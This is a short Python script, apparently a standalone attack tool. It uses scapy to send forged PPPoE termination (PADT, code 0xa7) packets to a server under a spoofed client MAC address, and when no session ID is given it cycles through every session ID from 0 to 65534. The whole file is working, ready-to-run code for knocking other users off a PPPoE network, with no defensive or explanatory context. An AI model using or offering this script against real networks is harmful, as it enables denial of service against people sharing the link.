import sys
from scapy.all import *

# server_mac = 'e4:35:c8:81:04:89'


def fuck_it(iface: str, server_mac: str, client_mac: str, session_id: int):
    print(
        f'iface: {iface}, server_mac: {server_mac}, client_mac: {client_mac}, session_id: {session_id}')
    p = Ether()/PPPoE()
    p.dst = server_mac
    p.src = client_mac
    p.type = 0x8863
    p.payload.code = 0xa7
    p.payload.sessionid = session_id
    p.payload.len = 0
    sendp(p, iface=iface, verbose=False)


def main():
    args = sys.argv
    if len(args) < 4:
        print(f'Usage: {args[0]} interface server_mac client_mac <session_id>')
        sys.exit(0)

    iface, s_mac, c_mac = args[1:4]

    session_id = 0
    if len(args) == 5:
        session_id = int(args[4])

    if session_id > 0:
        fuck_it(iface, s_mac, c_mac, session_id)

    else:
        for i in range(65535):
            fuck_it(iface, s_mac, c_mac, i)


if __name__ == '__main__':
    main()
